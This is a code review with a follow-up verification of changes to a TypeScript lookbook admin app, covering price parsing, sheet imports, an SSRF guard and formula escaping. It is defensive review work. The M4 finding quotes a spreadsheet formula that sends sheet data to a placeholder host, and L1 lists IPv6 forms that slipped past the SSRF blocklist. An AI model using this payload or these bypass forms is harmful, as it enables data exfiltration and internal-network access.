# Code review: SOP ops workflow support (uncommitted, `main`)

Date: 2026-11-30 · Plan (background only): `plans/261130-0921-sop-ops-workflow-support/plan.md`

## Scope and verification

- Reviewed: all modified and untracked files under `packages/shared/src`, `apps/api/src`, `apps/api/test`, `apps/web/src`, `apps/web/test`, plus `.env.example`, `apps/api/.env.example`, `infra/docker-compose.yml`. About 11k new lines, plus 746 added and 122 removed in modified files.
- `pnpm typecheck`: pass (shared, api, web, desktop, root).
- Tests: API 443/443 (54 files), web 943/943 (135 files), shared 243/243 (14 files).
- eslint on the changed workspaces: 0 errors. The 2 warnings are in the existing `apps/web/test/admin/outfit-editor.test.tsx`, not in new code.
- Probes I ran myself (scratchpad, no repo edits):
  - `isBlockedAddress` against IPv4 and IPv6 literal forms. Results are below.
  - The real Node `https.request` uses the guarded `lookup`: `https://localhost/` and `https://localtest.me/` both fail with `EBLOCKED`, not `ECONNREFUSED`.

## Critical

None found.

## High

### H1. Product form saves "289.000" as 289đ and pushes that price to the public site
- **Where:** `apps/web/src/components/admin/products/product-form-state.ts:52-56` (`toNumber`), used for `price` at `:68`.
- **What happens:**
  1. The operator types the price the way the site shows it: `289.000` (or `289,000`).
  2. `toNumber` turns the first `,` into `.`, so `Number('289.000')` gives `289`.
  3. That passes `priceVndSchema` (an integer ≥ 1), so the PUT/POST saves 289.
  4. `propagateProductToOutfits` copies 289 to every item with that code.
  5. Published outfits are revalidated, so the lookbook cards and the "Mua đồ" sheet show **"289đ"**.
- **Why nobody notices:** on edit the form keeps its state (same `key`). The input still shows `289.000`, and the snapshot matches, so the form is not dirty. The toast even reports how many outfits were updated.
- **Inconsistent with the other price inputs:** the item editor (`hooks/admin/editor-item.ts:60-63`, `parsePriceText`) and the sheet parser (`parseVnd`) both read `289.000` as 289000.
- **Fix:**
  - Parse `price` (and `soldCount`/`stock`) as whole VND: strip `.`, `,`, spaces, `đ`/`₫`, and reject anything else. Share one helper with `parsePriceText`, ideally in `packages/shared` next to `priceVndSchema`.
  - Keep the decimal-comma path only for `commissionValue`.
  - Add tests for `289.000`, `289,000` and `1.290.000`.

## Medium

### M1. Mapping import writes back a stale copy of the whole outfit (lost update, can re-publish)
- **Where:** `apps/api/src/services/sheet-import/mapping-sheet-import-service.ts:58-67` (`toUpdateBody` copies `slug/number/title/seoDescription/modelImage/status/showArrows` from the first read at `:83-85`), written at `:174`.
- **What happens:**
  1. Admin A applies a mapping that needs shop images. The fetches run one after another, up to `REMOTE_IMAGE_FETCH_TIMEOUT_MS` (10 s) per new item.
  2. Meanwhile admin B unpublishes the outfit, or renames its title or slug.
  3. The import then PUTs `status: 'published'` and the old title/slug. The outfit goes live again and B's edit is silently gone.
  4. The same applies to item edits made in the editor during that window.
- **Fix:**
  - Update only `items`, guarded by the version that was read: `findOneAndUpdate({ _id, updatedAt: record.updatedAt }, { $set: { items } }, { runValidators: true })`. On no match, answer 409 "outfit changed, preview again".
  - Re-run the publish rule against the current status inside the guarded write, or re-read status just before writing.
  - Revalidate as now.

### M2. Google mapping sync merges every outfit's rows when the outfit-number column is not recognised
- **Where:** `mapping-sheet-import-service.ts:107-112` filters only `if (outfitCell !== undefined ...)`. `sheet-aliases.ts:33` has `MAPPING_REQUIRED = ['productCode']`.
- **What happens:**
  1. The Google path reads the **whole** `2. outfit_product` tab.
  2. If the outfit column header is not in the aliases (the plan notes the real headers were never checked), no row is skipped.
  3. Every product code of every outfit is matched against outfit N. Codes not in N whose product has an `imageUrl` are planned as **new items** for N, with shop-image fetches on apply.
  4. Preview shows this, but one click on "Áp dụng" adds foreign products to a possibly published outfit.
- **Fix:** treat `outfitNumber` as a required column for the Google source (and probably for the paste source too, or at least when there are multiple outfit values). Otherwise refuse with "Thiếu cột Số outfit".

### M3. Renaming a product code orphans every outfit item that used it
- **Where:**
  - `apps/api/src/services/product-service.ts:70-81` (the code is part of the replace).
  - `apps/api/src/routes/admin-product-routes.ts:52-58` (propagation runs with the **new** code).
  - The web form leaves the code editable on edit: `products/product-form-fields.tsx:27-35`.
- **What happens:** the operator fixes a typo, P23 → P32. Items still carry `productCode: 'P23'`:
  - The usage panel shows 0 and delete warns about 0 outfits.
  - Later price or flash-sale edits never reach those items.
  - The test `products-catalogue.test.ts:112` shows renames are allowed.
- **Fix:** either make `code` immutable on PUT (409 when it differs; read-only input on edit), or rename items in the same operation (`updateMany({'items.productCode': old}, {$set: {'items.$[it].productCode': new}}, {arrayFilters: [{'it.productCode': old}], timestamps: false})`) and then propagate.

### M4. TSV export lets item text run as a formula when pasted into Google Sheets
- **Where:** `apps/web/src/lib/ops/ops-mapping-tsv.ts:11` (`cell` only replaces tabs and newlines). `name` and `variant` are free text (`:28`, `:30`).
- **What happens:**
  1. An item name or variant starts with `=`, `+`, `-` or `@`, for example a name taken from a shop listing through the catalogue (`buildNewItem` uses `product.name`).
  2. Sheets evaluates it on paste, e.g. `=IMAGE("https://x/?"&A1:Z50)` or `=IMPORTDATA(...)`.
  3. That can send sheet contents to a third party.
- **Likelihood:** low, since the data is admin- or sheet-sourced. The fix is one line.
- **Fix:** in `cell`, prefix values that start with `= + - @` with `'`. Keep `productCode` as is (its pattern cannot start with those characters).

### M5. Three different implementations of "apply catalogue to item"
- **Where:**
  - `apps/api/src/services/product-propagation-service.ts:19-42` clears the item price when the product has none.
  - `apps/api/src/services/sheet-import/mapping-sheet-row.ts:56-61` (`applyCatalogue`) also clears it.
  - `apps/web/src/hooks/admin/use-item-product-actions.ts:24-30` (`patchFromProduct`) **keeps** the item price when the product has none.
- **What happens:** "Điền từ danh mục" keeps a manually typed price, but the next product save or mapping import wipes it. All three must be edited for any rule change.
- **Fix:** one shared `catalogueFieldsForItem(product)` in `packages/shared` that returns the set/unset decision, used by all three. First decide whether a missing catalogue price clears the item price (see Q2).

### M6. Product sheet import does a DB round trip and a revalidation per changed row
- **Where:** `apps/api/src/services/sheet-import/product-sheet-import-service.ts:90-101`, which calls `propagateProductToOutfits` per product. That function (`product-propagation-service.ts:30-55`) runs a find, an updateMany and its own revalidate batches.
- **What happens:** the hourly cron (`sheet:sync-products`) or a full-tab sync after a sale changes about 200 prices.
  - That is about 200 × (findOne for the link check + findByIdAndUpdate + find + updateMany), run in sequence.
  - On top come about 200 separate revalidate POSTs (3 s timeout each). The same outfit, `/`, `/looks` and `/sitemap.xml` get revalidated once per product in it.
- **Fix:**
  - Add an option to `propagateProductToOutfits` to return the changed `OutfitPathRef`s instead of revalidating.
  - Collect them across the import, dedupe by outfit, and revalidate once in batches of 10 at the end.

## Low

- **L1. SSRF guard: some IPv6 forms are not blocked** (`apps/api/src/services/guarded-https.ts:17-27`). Probe results:
  - Allowed: `[::127.0.0.1]` (normalised to `::7f00:1`), `::ffff:0:7f00:1` (SIIT), `64:ff9b:1::a00:1` (local-use NAT64, which maps to 10.0.0.1 on a NAT64 network), `fec0::/10`, `2002::/16` (6to4), `100::/64`.
  - Risk: only exploitable on unusual networks, but cheap to close.
  - Fix: for IPv6, allow only `2000::/3` and then block `2001::/32`, `2001:db8::/32` and `2002::/16`; keep the IPv4-mapped handling. Or add `::/96`, `::ffff:0:0:0/96`, `64:ff9b:1::/48`, `fec0::/10`, `2002::/16` and `100::/64` to the blocklist.
- **L2. Redirect hops keep their socket open** (`guarded-https.ts:149-153`):
  - Problem: a 3xx response is `resume()`d and its request is never destroyed. `finally` and the timeout only destroy `active` (the last hop).
  - Risk: a hostile host can stream a 302 body forever and hold the socket past the timeout.
  - Fix: `response.destroy()` on redirect, or track every hop's request and destroy them all in `finally`.
- **L3. Google sync has no size cap** (`google-sheets-client.ts:111-117`):
  - The paste path is capped at 500k chars, but `response.json()` of a whole tab is not.
  - The mapping result lists one `skip` row per row of every other outfit.
  - Fix: cap the number of rows (or bytes), and count other-outfit rows in `summary.skip` without adding them to `rows`.
- **L4. Cached Google token is not dropped on a 401 from Sheets** (`google-sheets-client.ts:113-114`). After a key rotation or revocation, every call fails for up to an hour. Fix: set `cached = undefined` on 401.
- **L5. The flash-sale flag can never be cleared from the sheet when there is no flash column** (`product-sheet-row.ts:84-91`).
  - Problem: "Flash 199k" sets it; "250k" later leaves it set. The stale flag reaches outfits and forces the poster confirmation.
  - This is intentional per `sheet-import-products.test.ts:127`. Consider deriving `false` when the price cell is filled and has no "flash" hint.
- **L6. Duplicate-code handling in the mapping import has dead logic** (`mapping-sheet-import-service.ts:96, 118-121, 128`):
  - Problem: `seen` rejects the second row with the same code, so `claimed` never matters. An outfit holding the same product twice (two variants) can only have its first item mapped.
  - Fix: either support it (drop `seen`, keep `claimed`) or remove `claimed`.
- **L7. Exported anchors do not survive a round trip** (`ops-mapping-tsv.ts:8` rounds to 3 decimals; `mapping-sheet-row.ts:45`; `changedFields` at `:81`):
  - Problem: re-importing an export turns 50.345 into 50.3 and shows an `update` with an `anchor` change. Applying it bumps `updatedAt`, which changes the feed order, for a no-op.
  - Fix: export 4 decimals (0.01 % precision, matching the stored 2-decimal percent), or treat |Δ| < 0.05 as unchanged.
- **L8. Misleading doc comment in `mapping-sheet-row.ts:18`.** It says blank cells mean "leave as is", but a blank "Có trên lookbook" hides the item. That behaviour is intentional and tested; fix the comment.
- **L9. Two sources for the public origin:**
  - The editor's short link uses `window.location.origin` (`components/admin/outfit-short-link.tsx:10-13`); the ops page uses `SITE_URL`.
  - Problem: it is wrong whenever the admin is opened on another host (LAN share, tunnel, staging).
  - Fix: pass `SITE_URL` from the server page.
- **L10. Hard-coded "(sau 3–5 ngày)"** in `lib/ops/ops-notices.ts:22`, while the window comes from `OPS_METRICS_REVIEW_*_DAYS`. Fix: drop the numbers or pass them in.
- **L11. Step toggle buttons have no distinct accessible names** (`components/admin/ops/ops-step-row.tsx:38-46`):
  - Problem: the 8 toggles are all named "Đánh dấu xong" / "Bỏ đánh dấu".
  - Fix: add `aria-label={`${copy.label}: ${buttonLabel}`}`, or `aria-describedby` pointing at the label.
  - Related UX point: the `posted` lock is based on *saved* content, so typing a TikTok link without saving still shows "nhập link TikTok". Suggest "lưu bộ nội dung trước".
- **L12. Duplicate React keys** from `key={message}` (`sheet-import/sheet-import-result.tsx:15`, `sheet-import-rows-table.tsx:47`). Two identical messages in one row, e.g. the same bad text in sold and stock, produce key warnings. Fix: key by index plus message.
- **L13. Outfit number inputs accept `1e3` and `0x10`** (`hooks/admin/editor-state.ts:59-62`, `outfit-create-form.tsx:36`): `Number()` reads them as 1000 and 16. Fix: test `/^\d+$/` first (or reuse `parseOutfitNumber`).
- **L14. Poster crop uses the stored image size** (`poster-export-panel.tsx:49`) while `drawImage` uses the decoded image (`draw-poster.ts:121-124`). If the media URL ever serves a resized variant, the crop and anchors shift. Fix: use `loaded.assets.model.width/height` when present.
- **L15. `downloadBlob` revokes the object URL after 0 ms** (`lib/poster/export-poster-png.ts:27`), which is known to cancel downloads in some Safari/Firefox versions. Fix: revoke after about 1–10 s.
- **L16. Stale editor saves undo catalogue changes:** an editor opened before a product edit sends its stale item prices on save. This is a design note: document it, or re-apply catalogue fields server-side for coded items on PUT (see M5).
- **L17. Over the 200-line rule:** `apps/api/src/models/outfit-model.ts` (221 lines). Move the ops and link-check sub-schemas to `models/outfit-ops-schema.ts`.
- **L18. Queries load fields they don't use:** `admin-stats-service.ts` `listMetricsDue` loads full documents (items included); add `.select()` for the list fields. Public detail reads also load `ops`, which is never used: add `.select({ ops: 0 })`.

## Checked and found fine

- **SSRF guard:**
  - Only https on port 443; credentials in the URL are rejected.
  - IP literals are normalised by WHATWG URL: `0x7f.1`, `2130706433`, `0177.0.0.1` and `127.1` all become 127.0.0.1 and are blocked. IPv4-mapped forms (dotted and hex) are blocked.
  - DNS is resolved inside the connection (checked with the real Node client) and every A/AAAA answer is checked; a mixed public/private answer is rejected.
  - Every redirect hop is parsed and checked again. Redirects are capped (3 for images, 5 for the link check), and one timeout covers DNS, every hop and the body.
  - The body is capped by content-length and by streamed size. No `Accept-Encoding` is sent, so the caps apply to raw bytes. No cookies are forwarded.
  - Images pass a format allowlist (SVG rejected) and `limitInputPixels`.
- **Link check:**
  - Only visible items that have a link are checked.
  - The result is stored through the revision-guarded ops write after the slow phase, so step or content edits made during the run are kept.
  - The page check only opens fixed paths on the trusted internal origin.
- **Google:**
  - Fixed hosts, `redirect: 'error'` (the bearer token cannot follow a redirect), read-only scope.
  - Signing errors are swallowed into a fixed message. Neither the key nor the token appears in logs, errors or responses; the status endpoint only returns the range names.
  - Env validation is all-or-none and never echoes values. The cron entry point (`dist/scripts/...`) is compiled by `tsconfig.build.json`.
- **No leakage to visitors:**
  - `toPublicOutfitDto` copies item fields one by one and adds only `price`; hidden items are dropped.
  - The card DTO uses an explicit projection. Feed, collections and home all go through these mappers, and the admin preview uses the same mapper.
- **Search and injection:** `escapeRegex` plus a 100-char cap on outfit and product search; `#n` matches the number exactly. Params are strings or checked ObjectIds and queries are parsed with zod, so no operator injection.
- **AuthZ:**
  - Every new route sits under the `admin` router (`requireAdmin`); the Origin check is global for non-GET requests and the JSON-only middleware applies.
  - Every new client action handles a 401 by redirecting to login.
  - The editor's new links are covered by the global unsaved-changes guard.
- **XSS:** sheet, link-check and ops data are rendered as React text. Hrefs only come from https-validated fields, and the shop image preview uses `no-referrer`.
- **Ops read-modify-write:**
  - Guarded by `ops.revision`, or `$exists: false` for the first write; one retry, then 409.
  - `timestamps: false` keeps `updatedAt` and the feed order (tested).
  - Unchecking a step clears the later ones; `posted` needs the TikTok link and date; the content gate holds.
- **Propagation:** only outfits that actually change are written, using `arrayFilters` on the code and `timestamps: false`. Only published outfits are revalidated, in batches of 10 (at most 23 paths, under the cap of 50). The empty `$unset` case is tested.
- **Outfit PUT:**
  - `number: null` unsets, a missing `number` keeps it, and a missing `seoDescription` unsets it.
  - The editor is the only PUT client (the desktop app doesn't PUT); it always sends `seoDescription` when set, and `null` only when a saved number is cleared.
  - The partial unique index maps to a 409 on the field; the previous slug and number are revalidated.
- **`/[number]`:** only the canonical pattern is accepted and anything else 404s before any fetch (tested). Static routes take precedence, and the canonical URL stays `/look/<slug>`.
- **Poster:**
  - The cover-crop anchor mapping is correct (same scale on both axes).
  - An anchor outside the crop, or more than 3 cards on a side, blocks the export; crossings are tested on sampled curves.
  - A tainted canvas and a missing font are reported.
- **Sheet parsers:**
  - Reading: BOM, quoted cells with newlines and doubled quotes, tab vs comma detection, header detection by distinct aliases.
  - Prices: `289.000`, `289,000`, `289k`, `1,2tr` and ₫/VNĐ suffixes. Ratios: `%` and decimal comma.
  - A verified commission unit is never dropped.
- **Plan decisions:** D1–D11 are implemented as written, apart from the points above. No new dependency was added.

## Overall score: 8/10

Careful, well-tested work. The SSRF and secret handling are solid, and operations data is kept out of public responses. Score held back by one silent wrong-price bug in the product form (H1) and a few integrity edges in the import and catalogue flows (M1–M3).

## Unresolved questions

1. Should a product code be renameable at all? If yes, should items follow (M3)?
2. When the catalogue has no price, should item prices be cleared (propagation and mapping do this) or kept ("Điền từ danh mục" keeps them) (M5)?
3. Unquoted ranges like `0. product` have not been checked against the real Sheets API (the tests use a fake). The documented form for odd tab names is `'0. product'`.
4. Does the real sheet use `=HYPERLINK()` for affiliate links? Only `=IMAGE(` formulas are kept, so HYPERLINK cells would import their label and fail the https check.
5. Now that `[number]` catches every top-level path (there is no `public/favicon.ico`), are 404 renders for junk paths written to the ISR cache? `/look/[slug]` already had this exposure.

## Verification (2026-11-30, after the fixes)

Checked against the current code, not the fix reports: `fullstack-developer-261130-1105-api-review-fixes.md` and `-1115-web-review-fixes.md`. Wording-only diffs from the in-flight UI session were ignored.

**Runs:**
- `pnpm typecheck`: pass.
- Tests: API 482/482 (56 files), shared 244/244.
- Web: 1004/1005 in the full run. The one failure was `test/admin/ops/ops-review-fixes.test.tsx`: the other session was editing that file and `ops-prompts-panel.tsx`/`ops-copy.ts` at 13:05, during my run. Re-run alone after their edit: 8/8 pass.
- eslint: 0 errors (the same 2 old warnings in `outfit-editor.test.tsx`).

**Probes:**
- Blocklist: none of 11 common public v4/v6 addresses are blocked; all 13 internal forms are blocked.
- Redirect teardown (`response.destroy()` then `req.destroy()`): the socket closes, with no `error` event and no uncaught exception.
- Regression probes: the three items listed under "Regressions introduced by the fixes" below.

### Review items

| Item | Result | Evidence |
|---|---|---|
| H1 | **Fixed** | `apps/web/src/lib/parse-whole-vnd-text.ts:6-11`. Used for price, sold and stock (`product-form-state.ts:61-65, 76-79`) and the item editor (`hooks/admin/editor-item.ts:61`); commission keeps decimals (`:53-58`). Residual nit: grouping is not checked, so `289.5` reads as 2895. The API's `THOUSANDS` regex (`^\d{1,3}([.,]\d{3})+$`) would reject it. |
| M1 | **Fixed** (narrow residual) | `sheet-import/mapping-outfit-write.ts:13-21` writes only `items` with an `updatedAt` guard, else 409; called at `mapping-sheet-import-service.ts:172`. Test: `sheet-import-mapping-guards.test.ts:52-80`. Residual: catalogue propagation writes with `timestamps:false`, so a product edit during the image fetch is not seen by the guard and the stale catalogue values in `items` win. This was pre-existing; re-applying `catalogueItemFields` from a fresh product read just before the write would close it. |
| M2 | **Fixed** | `mapping-sheet-import-service.ts:82,87`; the Google path passes `requireOutfitColumn: true` (`google-sheet-sync-service.ts:43`); the web labels it "Mã outfit" (`products/product-copy.ts:86`). Cosmetic: the API message is still "Thiếu cột bắt buộc: outfitNumber" with the raw key (`sheet-import-result.ts` `unreadableMessages`). |
| M3 | **Fixed** | `product-service.ts:69-76` returns 400 with `fields.code`; the web input is disabled on edit (`product-form-fields.tsx:30-36`, `product-form.tsx:69`). |
| M4 | **Fixed** | `lib/ops/ops-mapping-tsv.ts:14-17, 33-36`. |
| M5 | **Fixed** | `catalogueItemFields` (`packages/shared/src/product-contract.ts:83-95`) is used by `product-propagation-service.ts:36`, `mapping-sheet-row.ts:59-65` and `hooks/admin/use-item-product-actions.ts:25-35`. |
| M6 | **Fixed** | `collectProductPropagation` + `revalidateOutfits` (dedupe by slug, batches of 10) in `product-propagation-service.ts:35-70`; one revalidation pass in `finally` at `product-sheet-import-service.ts:93-110`. |
| L1 | **Fixed** | `guarded-https.ts:23-31`; checked with my probe. |
| L2 | **Fixed** | `guarded-https.ts:153-157`. |
| L3 | **Fixed** | `google-sheets-client.ts:14-17, 133-155, 168`. |
| L4 | **Fixed** | `google-sheets-client.ts:124-130`. Nit: the first 401 body is not cancelled before the retry. |
| L5 | **Regressed (edge)** | `product-sheet-row.ts:90-92`. See R2. |
| L6 | **Fixed** | `claimed` removed (`mapping-sheet-import-service.ts:128`). |
| L7 | **Fixed** | `mapping-sheet-row.ts:67-71, 78, 92`. Editor anchors are 0.1 % steps (`anchor-from-pointer.ts`), so round trips are exact. Nit: 4-decimal sheet ratios at an exact half step can land on 0.05 plus float noise and still count as moved; `<= TOL + 1e-9` would cover it. |
| L8 | **Fixed** | `mapping-sheet-row.ts:18-21`. |
| L9 | **Fixed** | `outfit-short-link.tsx` takes `origin`; `SITE_URL` comes from `outfits/[id]/page.tsx:12` and `ops-workspace.tsx:68`. |
| L10 | **Fixed** | No "3–5" left in `ops-notices.ts` / `ops-copy.ts`. |
| L11 | **Fixed** | `ops-step-row.tsx:52`, `ops-copy.ts:85`; `CopyTextButton` has `ariaLabel` (`copy-text-button.tsx:14,41`). |
| L12 | **Fixed** | `sheet-import-result.tsx:15`, `sheet-import-rows-table.tsx:47`. |
| L13 | **Fixed** | `parseOutfitNumber` in `editor-state.ts:60`, `outfit-create-form.tsx:37`, `use-sheet-import.ts:56`. `015` is now rejected rather than read as 15; this is consistent with the canonical URL rule. |
| L14 | **Fixed** | `poster-export-panel.tsx:60-64`. |
| L15 | **Fixed** | `export-poster-png.ts:18,30`. |
| L16 | **Accepted limit, not documented** | I found no mention in `docs/sop-ops-workflow.md` or elsewhere in `docs/`. |
| L17 | **Fixed** | `models/outfit-model.ts` is 112 lines; `models/outfit-ops-schema.ts` is 111. |
| L18 | **Fixed** | `admin-stats-service.ts:13-15,26`; `PUBLIC_EXCLUDE` in `public-outfit-service.ts:17-37` and `public-outfit-feed-service.ts:27`. Combining it with `importReference` `select:false` is fine. |
| Q3 | **Addressed** | `toSheetRange` (`google-sheets-client.ts:74-75`) quotes the tab name. Still not tried against the real API. |
| Q4 | **Addressed, but see R1** | |
| Q5 | **Closed** | Coordinator checked live: junk paths return 404 with `no-store` and no `x-nextjs-cache`. |

### Regressions introduced by the fixes

- **R1 (Medium): Google sync now imports `=HYPERLINK(…)` formula text into text columns.**
  - Where: `google-sheets-client.ts:68,88`. `mergeSheetValues` keeps the formula for any `=HYPERLINK(` cell in any column, but only `affiliateUrl` and `imageUrl` unwrap it (`sheet-cell-parsers.ts:15-31`, `product-sheet-row.ts:53,58`).
  - Probe: a name cell shown as "Áo blazer kem" but holding `=HYPERLINK("https://s.shopee.vn/abc","Áo blazer kem")` imports as that formula text, with no error.
  - Same for the mapping "Tên hiển thị" (`mapping-sheet-row.ts:29-31`). That value becomes the item name on the public lookbook if it is ≤ 80 chars, and the preview only lists changed field names, so the admin can't see it.
  - Before the fix, Google gave the displayed label for these cells.
  - Fix (either works):
    - Keep both grids and use the formula only for the link and image fields.
    - Or add an `extractCellText` that turns `=HYPERLINK("url","label")` into `label` and use it for name, variants, note, displayName and productCode. This also helps "Show formulas" pastes.
- **R2 (Low): a blank price and note now clears the flash-sale flag.**
  - Where: `product-sheet-row.ts:90-92`. The flag is derived whenever the price or note *column* exists, even when both cells are empty.
  - Probe: a stored product on flash sale, with a row whose price and note are blank, gives `isFlashSale` cleared and `changes: ['isFlashSale']`.
  - This contradicts the "empty cells keep the old value" rule at `:41-43`.
  - Fix: `else if (raw('price') || raw('note')) flash = …`.
- **R3 (Low): preview misses link conflicts for HYPERLINK cells.**
  - Where: `product-sheet-import-service.ts:47`. `linkKeys` is built from the raw cell (the formula text) instead of `extractLinkUrl(...)`.
  - Effect: for HYPERLINK cells the DB owner lookup misses, so preview shows `create`/`update` and apply then fails the row with "Link đã dùng cho mã …" (still caught by `assertLinkFree`).
  - Fix: run the cell through `extractLinkUrl` before `normalizeAffiliateUrlKey`.
- **Nit:** `getGoogleSheetSyncStatus` (`app/admin/_lib/admin-product-api.ts:29-44`) rethrows only `NEXT_REDIRECT` digests. `unstable_rethrow(error)` from `next/navigation` also covers Next's other control-flow errors. Harmless today because the protected layout already makes the route dynamic.

### Updated score: 9/10

H1 and M1–M6 are fixed with tests. Of the 18 low-severity items, 16 are fixed, L5 regressed at an edge (R2) and L16 is an accepted limit that isn't documented yet. Q3 and Q4 are addressed and Q5 is closed. One point is held back for R1: Google sync can publish formula text as item names. R2 and R3 are small follow-ups.
